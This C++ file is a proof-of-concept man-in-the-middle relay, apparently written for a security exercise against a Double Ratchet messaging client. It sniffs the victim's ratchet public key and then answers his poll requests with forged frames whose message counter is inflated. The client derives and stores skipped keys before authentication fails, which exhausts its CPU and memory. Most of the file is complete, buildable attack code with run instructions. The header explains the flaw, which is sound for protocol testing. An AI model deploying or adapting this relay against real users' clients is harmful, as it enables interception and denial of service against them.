// attack0.cpp - Message-counter inflation -> skipped-key resource exhaustion
//
// Scenario (from the brief): Mallory is an on-path MITM between the server and
// Bob. Bob reaches the server THROUGH Mallory. Mallory tampers with the
// Double Ratchet header so the message number `n` is far ahead of Bob's
// current receiving counter.
//
// Why it works (see protocol.md, ratchet_decrypt / skip_message_keys):
//
//   def ratchet_decrypt(st, header, ct):
//       ...
//       skip_message_keys(st, header["n"])   # <-- runs BEFORE aead_decrypt
//       mk, st.CKr = kdf_ck(st.CKr)
//       return aead_decrypt(mk, ct, ...)      # authentication happens HERE
//
//   def skip_message_keys(st, until):
//       if until - st.Nr > MAX_SKIP: raise   # MAX_SKIP = 1000
//       while st.Nr < until:
//           mk, st.CKr = kdf_ck(st.CKr)
//           st.skipped[(st.DHr, st.Nr)] = mk  # store a key per skipped index
//           st.Nr += 1
//
// The header field `n` is *unauthenticated input that drives work*: the
// receiver derives and STORES (until - Nr) message keys, each an HMAC chain
// step, BEFORE the AEAD tag is ever checked. The AEAD tag binds the header, so
// a tampered frame ultimately fails to decrypt - but only AFTER the skip loop
// has already burned CPU and committed up to MAX_SKIP keys to st.skipped.
//
// A single frame is capped at MAX_SKIP=1000 skips. But nothing caps the number
// of frames: by sending a stream of frames whose `n` advances ~1000 at a time,
// Mallory forces Bob to derive 1000 keys per frame indefinitely, and (if the
// client does not roll back st.Nr / st.skipped when the subsequent AEAD check
// fails) those keys accumulate -> unbounded memory + sustained CPU. That
// rollback question is exactly what the measurement below answers.
//
// This PoC is a transparent TCP relay that Bob connects through. It:
//   1) relays normally and SNIFFS one real frame to learn Bob's current
//      ratchet public key `dh` (so forged frames stay on the same chain and
//      reach skip_message_keys rather than triggering a DH ratchet),
//   2) then answers Bob's subsequent `poll` requests ITSELF with a batch of
//      forged frames carrying the real `dh`, inflated `n`, and junk ciphertext.
//
// Build:  g++ -O2 -std=c++17 -o attack0 attack0.cpp
// Run:    ./attack0 [listen_port] [server_host] [server_port] [step] [batch]
//   listen_port : port Bob connects to (point Bob at it via --port)
//   server_host:server_port : the real server (default 127.0.0.1:9000)
//   step  : how far to advance n per forged frame (default 1000 = MAX_SKIP)
//   batch : forged frames per intercepted poll (default 40)
//
// Style: raw sockets + poll(), no threads, no exceptions, no smart pointers.

#include <netdb.h>
#include <netinet/in.h>
#include <poll.h>
#include <sys/socket.h>
#include <unistd.h>

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>

static int dial(const char *host, const char *port) {
    struct addrinfo hints;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    struct addrinfo *res = nullptr;
    int e = getaddrinfo(host, port, &hints, &res);
    if (e != 0) {
        fprintf(stderr, "getaddrinfo: %s\n", gai_strerror(e));
        exit(1);
    }
    int fd = -1;
    for (struct addrinfo *p = res; p; p = p->ai_next) {
        fd = socket(p->ai_family, p->ai_socktype, p->ai_protocol);
        if (fd < 0) continue;
        if (connect(fd, p->ai_addr, p->ai_addrlen) == 0) break;
        close(fd);
        fd = -1;
    }
    freeaddrinfo(res);
    if (fd < 0) {
        fprintf(stderr, "connect to server failed\n");
        exit(1);
    }
    return fd;
}

static int listen_on(const char *port) {
    struct addrinfo hints;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_flags = AI_PASSIVE;
    struct addrinfo *res = nullptr;
    if (getaddrinfo(nullptr, port, &hints, &res) != 0) {
        perror("getaddrinfo");
        exit(1);
    }
    int fd = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (fd < 0) {
        perror("socket");
        exit(1);
    }
    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    if (bind(fd, res->ai_addr, res->ai_addrlen) != 0) {
        perror("bind");
        exit(1);
    }
    freeaddrinfo(res);
    if (listen(fd, 4) != 0) {
        perror("listen");
        exit(1);
    }
    return fd;
}

static void send_all(int fd, const std::string &s) {
    size_t off = 0;
    while (off < s.size()) {
        ssize_t n = send(fd, s.data() + off, s.size() - off, 0);
        if (n <= 0) return;  // relay direction dead; let main loop clean up
        off += (size_t)n;
    }
}

// extract a quoted string field value (first match)
static std::string jstr(const std::string &j, const std::string &key) {
    std::string pat = "\"" + key + "\"";
    size_t p = j.find(pat);
    if (p == std::string::npos) return "";
    p = j.find(':', p);
    if (p == std::string::npos) return "";
    p = j.find('"', p);
    if (p == std::string::npos) return "";
    p++;
    std::string v;
    while (p < j.size() && j[p] != '"') {
        if (j[p] == '\\' && p + 1 < j.size()) v.push_back(j[p++]);
        v.push_back(j[p++]);
    }
    return v;
}

int main(int argc, char **argv) {
    const char *lport = argc > 1 ? argv[1] : "9100";
    const char *shost = argc > 2 ? argv[2] : "127.0.0.1";
    const char *sport = argc > 3 ? argv[3] : "9000";
    long step = argc > 4 ? atol(argv[4]) : 1000;   // MAX_SKIP
    int batch = argc > 5 ? atoi(argv[5]) : 40;

    // junk ciphertext: base64 of 48 zero bytes (24B nonce-area + tag); AEAD will
    // reject it, but only after the skip loop has done its work.
    const char *JUNK_CT =
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";

    int lfd = listen_on(lport);
    fprintf(stderr, "[*] attack0 relay on :%s -> %s:%s (step=%ld, batch=%d)\n",
            lport, shost, sport, step, batch);
    fprintf(stderr, "[*] Point Bob at this port:  --server-addr host.docker.internal --port %s\n",
            lport);

    for (;;) {
        int bob = accept(lfd, nullptr, nullptr);
        if (bob < 0) {
            perror("accept");
            continue;
        }
        int srv = dial(shost, sport);
        fprintf(stderr, "[+] Bob connected; upstream opened.\n");

        std::string dh;          // sniffed ratchet pubkey of Bob's peer
        bool armed = false;      // true once dh is known -> start forging
        long forged_n = 0;       // running inflated message number
        long frames_forged = 0;
        std::string buf_s2b;     // line buffer server->bob

        struct pollfd pfd[2];
        pfd[0].fd = bob;
        pfd[1].fd = srv;
        char tmp[65536];

        bool dead = false;
        while (!dead) {
            pfd[0].events = POLLIN;
            pfd[1].events = POLLIN;
            int r = poll(pfd, 2, -1);
            if (r < 0) break;

            // ---- Bob -> server ------------------------------------------
            if (pfd[0].revents & POLLIN) {
                ssize_t n = recv(bob, tmp, sizeof(tmp), 0);
                if (n <= 0) break;
                std::string chunk(tmp, (size_t)n);
                // If armed and this is a poll, answer it ourselves (hijack).
                if (armed && chunk.find("\"type\":\"poll\"") != std::string::npos) {
                    // Build one forged frames response with `batch` frames.
                    std::string out = "{\"type\":\"frames\",\"frames\":[";
                    for (int i = 0; i < batch; i++) {
                        forged_n += step;
                        if (i) out += ",";
                        out += "{\"from\":\"alice\",\"to\":\"bob\",\"header\":{";
                        out += "\"dh\":\"" + dh + "\",";
                        out += "\"pn\":0,\"n\":" + std::to_string(forged_n);
                        out += "},\"ct\":\"";
                        out += JUNK_CT;
                        out += "\"}";
                        frames_forged++;
                    }
                    out += "]}\n";
                    send_all(bob, out);
                    fprintf(stderr, "[>] hijacked poll: fed %d forged frames "
                            "(n up to %ld, total forged=%ld)\n",
                            batch, forged_n, frames_forged);
                } else {
                    send_all(srv, chunk);  // forward normally
                }
            }

            // ---- server -> Bob ------------------------------------------
            if (pfd[1].revents & POLLIN) {
                ssize_t n = recv(srv, tmp, sizeof(tmp), 0);
                if (n <= 0) break;
                buf_s2b.append(tmp, (size_t)n);
                size_t nl;
                while ((nl = buf_s2b.find('\n')) != std::string::npos) {
                    std::string line = buf_s2b.substr(0, nl + 1);
                    buf_s2b.erase(0, nl + 1);
                    // Sniff the first real frame addressed to bob to learn dh.
                    if (!armed && line.find("\"type\":\"frames\"") != std::string::npos
                        && line.find("\"dh\"") != std::string::npos) {
                        dh = jstr(line, "dh");
                        if (!dh.empty()) {
                            armed = true;
                            forged_n = 0;  // forged frames step from here
                            fprintf(stderr, "[*] sniffed Bob's ratchet dh=...%s; "
                                    "arming forge.\n",
                                    dh.size() > 8 ? dh.substr(dh.size() - 8).c_str()
                                                  : dh.c_str());
                        }
                    }
                    send_all(bob, line);  // deliver the real frame too
                }
            }
        }
        close(bob);
        close(srv);
        fprintf(stderr, "[-] session closed (forged %ld frames total)\n",
                frames_forged);
    }
    return 0;
}
